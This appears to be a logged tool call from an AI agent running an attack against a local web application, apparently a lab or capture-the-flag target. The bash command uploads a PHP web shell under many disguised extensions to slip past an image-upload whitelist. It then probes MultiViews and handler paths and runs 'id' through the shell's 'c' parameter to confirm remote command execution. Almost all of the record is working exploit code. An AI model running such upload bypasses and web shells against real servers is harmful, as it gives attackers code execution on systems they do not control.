# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/xb || exit 1\nU=http://127.0.0.1:32975\nfor n in shell.PHP shell.pHp shell.phtml shell.php5 shell.phar shell.jpeg shell.JPG shell.php.jpg.jpg; do\n  cp shell.php.jpg \"$n\"\n  R=$(curl -s -m 15 -F \"userfile=@$n;type=image/jpeg\" -F 'submit=Upload Image' $U/index.php | tr -d '\\r' | grep -Eo \"href='[^']*'|Invalid Image file\" | tr '\\n' ' ')\n  printf '%-20s =\u003e %s\\n' \"$n\" \"$R\"\ndone\nprintf '\\n--- MultiViews / handler probes ---\\n'\nfor p in /upload/shell.php /upload/shell /upload/shell.php.jpg/ /upload/shell.pHp /upload/.htaccess /upload/shell.jpeg; do\n  printf '%-28s ' \"$p\"\n  curl -s -o /tmp/xb/o.txt -w 'code=%{http_code} type=%{content_type} size=%{size_download}\\n' \"$U$p\"\ndone\nprintf '\\n--- shell.php via c=id body ---\\n'\ncurl -s \"$U/upload/shell.php?c=id\" | head -5\nprintf '\\n===== END =====\\n'","directly_call_reason":"测试扩展名变体是否通过白名单，以及 MultiViews/大小写解析能否触发 PHP 执行","identifier":"ext_variants_and_multiviews","timeout":90},"identifier":"ext_variants_and_multiviews"}
```

